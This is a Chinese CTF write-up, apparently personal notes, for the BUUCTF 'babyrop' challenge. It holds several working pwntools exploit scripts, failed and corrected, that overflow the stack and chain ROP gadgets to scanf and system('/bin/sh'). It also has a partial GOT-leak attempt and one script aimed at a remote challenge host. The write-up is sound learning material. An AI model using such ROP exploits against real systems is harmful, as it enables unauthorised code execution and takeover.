

- [[#这道题就是一个很简单的栈溢出，但是我们搞复杂了，既然都复杂了，那就试试复杂的方法吧|这道题就是一个很简单的栈溢出，但是我们搞复杂了，既然都复杂了，那就试试复杂的方法吧]]
	- [[#这道题就是一个很简单的栈溢出，但是我们搞复杂了，既然都复杂了，那就试试复杂的方法吧#咱们先试试第一个|咱们先试试第一个]]
		- [[#咱们先试试第一个#关键区别对比|关键区别对比]]
			- [[#关键区别对比#你之前失败的代码：|你之前失败的代码：]]
			- [[#关键区别对比#成功的代码：|成功的代码：]]
			- [[#关键区别对比#执行流程可视化|执行流程可视化]]
		- [[#咱们先试试第一个#总结技巧|总结技巧]]
		- [[#咱们先试试第一个#我去真是神了|我去真是神了]]
- [[#第二个payload有了第一个的思路后应该就很好出来了|第二个payload有了第一个的思路后应该就很好出来了]]
- [[#失败的exp1|失败的exp1]]
- [[#修正后的exp1|修正后的exp1]]
- [[#失败的exp2|失败的exp2]]
- [[#修正之后exp2|修正之后exp2]]
- [[#成功的exp|成功的exp]]
- [[#cat flag得不到flag？|cat flag得不到flag？]]




# 这道题就是一个很简单的栈溢出，但是我们搞复杂了，既然都复杂了，那就试试复杂的方法吧

第一个exp是调用scanf读入binsh的思路
第二个exp是打印出程序内函数的got表地址进而得到libc基址从而使用libc的思路

## 咱们先试试第一个

```python
from pwn import *

context(arch='amd64', os='linux')
context.log_level = 'debug'

p = process('./babyrop')

system = 0x400490
pop_rdi = 0x400683
pop_rsi_r15 = 0x400681
scanf = 0x4004c0
main_addr = 0x4005D6
format_str = 0x4006c5

# 找一个真正可写的段
# 用 readelf -S babyrop 查看，或者用 vmmap
# 这里用 .bss 段
data_section = 0x601028  # .bss 段起始

offset = 0x18  # 24 bytes

payload = b'a' * offset
payload += p64(pop_rdi) + p64(format_str)
payload += p64(pop_rsi_r15) + p64(data_section) + p64(0)
payload += p64(scanf)
payload += p64(pop_rdi) + p64(data_section)
payload += p64(system)

p.recvuntil(b"What's your name?")
p.sendline(payload)
p.sendline(b'/bin/sh')

p.interactive()
```

### 关键区别对比

![Pasted image 20260412160833.png](<../pictures/Pasted image 20260412160833.png>)


>[!ERROR]
>注意这里，我们失败的exp使用的是第二行的那个地址段，这个地址段虽然是空的但它不可写

#### 你之前失败的代码：
```python
payload = b'a' * 0x10 + p64(0xdeadbeaf) + p64(ret) + p64(rdi_ret) + p64(ret) + p64(format_s)
payload += p64(ret) + p64(rsi_ret) + p64(data_a) + p64(0xdeadbeaf)
payload += p64(scanf) + p64(ret) + p64(ret) + p64(main_addr)
```

**问题**：
1. **多余的 `ret` gadget**：每个 `p64(ret)` 都会让程序执行一个 `ret` 指令，这会"消耗"栈上的一个地址，导致后续的 gadget 地址错位
2. **栈偏移错误**：用了 `0x10 + p64(0)` 但实际应该是 `0x18` 字节
3. **没有在 scanf 后立即调用 system**：你返回 main 想再次执行，但 main 会重新打印提示并等待输入，而你的 `p.recv()` 没有处理这个

#### 成功的代码：
```python
payload = b'a' * offset  # 正确填充 24 字节
payload += p64(pop_rdi) + p64(format_str)      # 设置 scanf 参数1
payload += p64(pop_rsi_r15) + p64(data_section) + p64(0)  # 设置 scanf 参数2
payload += p64(scanf)                          # 调用 scanf
payload += p64(pop_rdi) + p64(data_section)    # 设置 system 参数
payload += p64(system)                         # 调用 system
```

**成功原因**：
1. **正确的栈布局**：ROP 链连续排列，没有多余的 `ret`
2. **一次性完成**：`scanf` 写入 `/bin/sh` 后**立即**调用 `system`，不需要返回 main
3. **正确的 gadget 使用**：
   - `pop rdi ; ret` - 设置第一个参数
   - `pop rsi ; pop r15 ; ret` - 设置第二个参数（r15 随便填个 0）
   - 两个 gadget 配合完美

#### 执行流程可视化

```
栈溢出前的栈：
[返回地址] ← 我们要覆盖这里

覆盖后的栈：
[pop_rdi 地址]
[format_str]      ← scanf 的第一个参数 "%s"
[pop_rsi_r15 地址]
[data_section]    ← scanf 的第二个参数（写入位置）
[0]               ← pop r15 的占位符
[scanf 地址]      ← 调用 scanf
[pop_rdi 地址]
[data_section]    ← system 的第一个参数 "/bin/sh"
[system 地址]     ← 调用 system

执行流程：
1. main 函数 ret → 执行 pop_rdi
2. RDI = format_str
3. ret → 执行 pop_rsi_r15  
4. RSI = data_section, R15 = 0
5. ret → 执行 scanf("%s", data_section)
6. scanf 等待输入，你发送 "/bin/sh" 写入 data_section
7. scanf 返回后 ret → 执行 pop_rdi
8. RDI = data_section (现在指向 "/bin/sh")
9. ret → 执行 system("/bin/sh")
10. 获得 shell！
```

### 总结技巧

1. **画栈图**：写 ROP 链时画出栈布局
2. **gadget 对齐**：每个 `pop` 指令都需要对应的数据在栈上
3. **避免多余的 ret**：除非需要对齐栈或绕过某些检查
4. **gdb 调试**：用 `gdb.attach()` 查看每个 gadget 是否按预期执行


### 我去真是神了

```python
from pwn import *

context(arch='amd64', os='linux')
context.log_level = 'debug'

# 本地/远程
p = process('./babyrop')
# p = remote('node5.buuoj.cn', 27184)

# 地址
system = 0x400490
pop_rdi = 0x400683
pop_rsi_r15 = 0x400681
scanf = 0x4004c0
main_addr = 0x4005D6
format_str = 0x4006c5
data_section = 0x601028  # .bss 段

offset = 0x18  # 24 bytes

# ========== 第一次溢出：写入 /bin/sh ==========
payload1 = b'a' * offset
payload1 += p64(pop_rdi) + p64(format_str)      # scanf("%s", ...)
payload1 += p64(pop_rsi_r15) + p64(data_section) + p64(0)
payload1 += p64(scanf)                          # 调用 scanf
payload1 += p64(main_addr)                      # 返回到 main 重新执行

p.recvuntil(b"What's your name?")
p.sendline(payload1)
p.sendline(b'/bin/sh')  # 写入 data_section

# ========== 第二次溢出：执行 system ==========
# 程序重新执行 main，再次打印提示
p.recvuntil(b"What's your name?")  # 关键：等待第二次提示

payload2 = b'a' * offset
payload2 += p64(pop_rdi) + p64(data_section)    # system("/bin/sh")
payload2 += p64(system)

p.sendline(payload2)

p.interactive()
```


>[!IMPORTANT]
>这里注意，如果把第二次的payload也删了的话，单就调试的话，也是直接退出程序的，因为程序出错了，所以肯定不会在那里待着让你继续输入，所以不要一步步来




# 第二个payload有了第一个的思路后应该就很好出来了






# 失败的exp1
```python
from pwn import *

context(arch='amd64', os='linux')
context.log_level = 'debug'

p = process('./babyrop')
# gdb.attach(p, 'b *0x400614')

system = 0x400490
rdi_ret = 0x0000000000400683
rsi_ret = 0x0000000000400681
scanf = 0x4004c0
data_a = 0x600fa0
main_addr = 0x4005D6
ret = 0x0000000000400479

p.recvuntil(b"What's your name? ")

payload = b'a' * 0x10 + p64(0) + p64(rdi_ret) + p64(0x4006C5)
payload += p64(rsi_ret) + p64(data_a) + p64(0)
payload += p64(scanf) + p64(ret) + p64(ret) + p64(main_addr)

p.sendline(payload)
p.sendline(b'/bin/sh')

p.recv()

```

# 修正后的exp1

```python
from pwn import *

context(arch='amd64', os='linux')
context.log_level = 'debug'

p = process('./babyrop')
# gdb.attach(p, 'b *0x400614')

system = 0x400490
rdi_ret = 0x0000000000400683
rsi_ret = 0x0000000000400681
scanf = 0x4004c0
data_a = 0x601060
main_addr = 0x4005D6
ret = 0x0000000000400479

p.recvuntil(b"What's your name? ")

payload = b'a' * 0x10 + p64(0) + p64(rdi_ret) + p64(0x4006C5)
payload += p64(rsi_ret) + p64(data_a) + p64(0)
payload += p64(scanf) + p64(ret) + p64(ret) + p64(main_addr)

p.sendline(payload)
p.sendline(b'/bin/sh')
p.recvuntil(b"What's your name? ")

payload = b'a' * 0x18 + p64(rdi_ret) + p64(data_a) + p64(system)
p.sendline(payload)

p.interactive()

```


# 失败的exp2
```python
from pwn import *

context(arch='amd64', os='linux')
context.log_level = 'debug'

p = process('./babyrop')
elf = ELF('./babyrop')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
# gdb.attach(p, 'b *0x4005F9')

system = 0x400490
rdi_ret = 0x0000000000400683
rsi_ret = 0x0000000000400681
scanf = 0x4004c0
data_a = 0x600fa0
ret = 0x0000000000400479
prinf = elf.plt['printf']
print_got = elf.got['printf']

p.recvuntil(b"What's your name? ")

payload = b'a' * 0x10 + p64(0xdeadbeaf) + p64(ret) + p64(rdi_ret) + p64(print_got)
payload += p64(prinf)

p.sendline(payload)

p.recv()
pause()
```

# 修正之后exp2

```python

```


# 成功的exp

```python
from pwn import *

# 本地/远程二选一
# p = process('./babyrop')
p = remote('node5.buuoj.cn', 27184)  # BUUCTF 环境

# 题目固定地址（直接抄）
pop_rdi_ret = 0x400683  # ROPgadget 找到
binsh        = 0x601048  # .data 段的 /bin/sh
system       = 0x400490  # PLT 中的 system

# 栈溢出偏移：0x10 缓冲区 + 0x8 旧 rbp
payload = b'a' * (0x10 + 0x8)
payload += p64(pop_rdi_ret)
payload += p64(binsh)
payload += p64(system)

p.sendline(payload)
p.interactive()
```


# cat flag得不到flag？

find / -name 'flag'